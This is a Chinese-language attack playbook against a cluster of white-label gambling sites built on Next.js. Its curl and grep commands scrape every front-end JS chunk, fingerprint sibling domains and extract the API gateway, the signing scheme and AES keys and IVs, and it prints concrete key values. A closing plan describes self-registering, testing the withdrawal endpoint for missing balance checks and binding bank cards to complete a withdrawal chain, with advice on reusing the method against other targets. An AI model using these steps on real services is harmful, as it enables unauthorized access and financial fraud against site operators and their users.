# Next.js 白标博彩站群：前端 chunk 匿名全量暴露（网关/签名/AES/接口契约）

## 适用面
- 多品牌白标博彩站群：主域 + 大量 .vip 类品牌域，可能跑在非标端口（如 :9972 / :7443）
- 前端为 Next.js（`/_next/static/chunks/*.js`），三站同构 = 同一运营商同一构建
- 后端为 Moleculer 微服务（返回 `ServiceNotFoundError`）

## 一、识别站群同构（证明是同一运营商）
```bash
for u in https://www.<brand1>.vip/ https://www.<brand2>.vip:9972/ https://www.<brand3>.vip:7443/; do
 curl -sk -A "Mozilla/5.0" -o /dev/null -w "%{http_code} %{size_download} $u\n" "$u"
done
# 判据：均为 200、体积同量级（本例子 359121B），页面 <title> 为博彩品牌名、
# 引用同一批 /_next/static/chunks/*.js、页面内出现同一牌照/运营商片段（如 target140.example.com、target141.example.com 牌照PDF）
```

## 二、抓全量 chunk（无鉴权）
```bash
curl -sk -A "Mozilla/5.0" https://www.<brand>.vip/ -o home.html
# 提取全部 chunk 路径后逐个下载
grep -oE '/_next/static/chunks/[^"]+\.js' home.html | sort -u > chunks.txt
mkdir -p chunks
while read -r p; do
 f=chunks/$(basename "$p")
 curl -sk -A "Mozilla/5.0" -o "$f" "https://www.<brand>.vip$p"
done < chunks.txt
# 本案例 29 个 chunk、约 5.7MB，全部 200。无 Cookie/token。

## 三、在 chunk 里挖敏感常量
```bash
grep -rhoE 'baseURL:"[^"]+"' chunks/
grep -rhoE '.{0,40}concat\("prod"\).{0,20}' chunks/ # 签名串 = <appKey> + ":" + env
grep -rhoE '"[A-Za-z0-9$/(+.\-]{16}"' chunks/ # 16 字符 AES key/iv 候选
grep -rhoE '/entry/[a-zA-Z]+|/mine/[a-zA-Z/]+' chunks/ | sort -u
```
本案例命中（**打别的同类目标时重新提取，勿照抄**）：
- 网关：`baseURL:"https://production-microservices.target142.example.com"`，默认头 `Content-Type: application/json` + `x-api-client: h5`
- 缓存签名：`"<appKey>".concat("prod")`（形如 `5de34465a6bce6f337c1a7dd68b91aef:prod`，即 appKey + ":" + 环境名）
- 请求体加解密：crypto-js AES-CBC，**key == iv**（本案例 `A-DB/(z$/?13cfae`，另有一套 `N2841A3412APCD6F/AUCDTF12H41P34Y2` 形式的常量，按实际函数上下文判断是请求 key 还是响应 key）
- 接口契约（完整资金写面）：`/entry/login` `/entry/register` `/mine/finance/myWallet` `/mine/finance/withDraw` `/mine/cards/addBankCards`（另有约 12 种绑卡子接口）/`/mine/userInfo/secondaryPassword`/代理注册等

## 四、网关存活判据（本案例此处止步）
```bash
curl -sk -X POST https://production-microservices.target142.example.com/api/mobile/getAnnouncement \
 -H 'Content-Type: application/json' -H 'X-API-CLIENT: h5' \
 -H 'X-API-VERSION: 1.0.0' -H 'X-API-ORIGIN-SITE: -1' -d '{}'
# 本案例返回 404 {"name":"ServiceNotFoundError","data":{"action":"mobile.getAnnouncement"}}
# 判据：说明网关存活（Moleculer 框架回包），但该 action 映射名不对 → 需从 chunk 里
# 找前端实际调用的完整 url/action 名（grep 形如 /api/<服务>/<方法> 或 url:"..." 的拼接），
# 不要盲目猜 action。

## 五、拿到这些后怎么继续（本次未做，留给下一轮）
1. 从 chunk 复刻 AES-CBC(key=iv) 加解密 + 签名：`sign = md5(<appKey>:<env> + 时间戳 + 参数?)` 之类，需看签名函数体确定拼接顺序；
2. 用复刻的客户端发 `/entry/register` 自助注册 → 登录拿到会话；
3. 有会话后再看 `/mine/finance/withDraw` 是否有余额/资格校验（同行业常见缺陷：客户端传 amount/payout/status）；
4. 绑卡接口（addBankCards）自加卡 → 提现链路闭环验证，务必留痕截图。

## 六、失败常见原因
- 网关直连 404：action 名错；从 chunk 的 url 拼接逻辑里精确还原，不要猜。
- 签名不对：`concat("prod")` 只是 appKey+env，完整签名函数通常还叠加时间戳/body 排序，必须读函数体。
- AES 解密乱码：key==iv 确认，模式 CBC + PKCS7，且有些常量是 base URL 拼接不是密钥。
- 站点 403/空 UA 被拦：换正常浏览器 UA；本案例直连可达，无需代理。
- chunk 文件名带 hash，硬编码路径会失效 → 每次都从首页 HTML 重新提取。
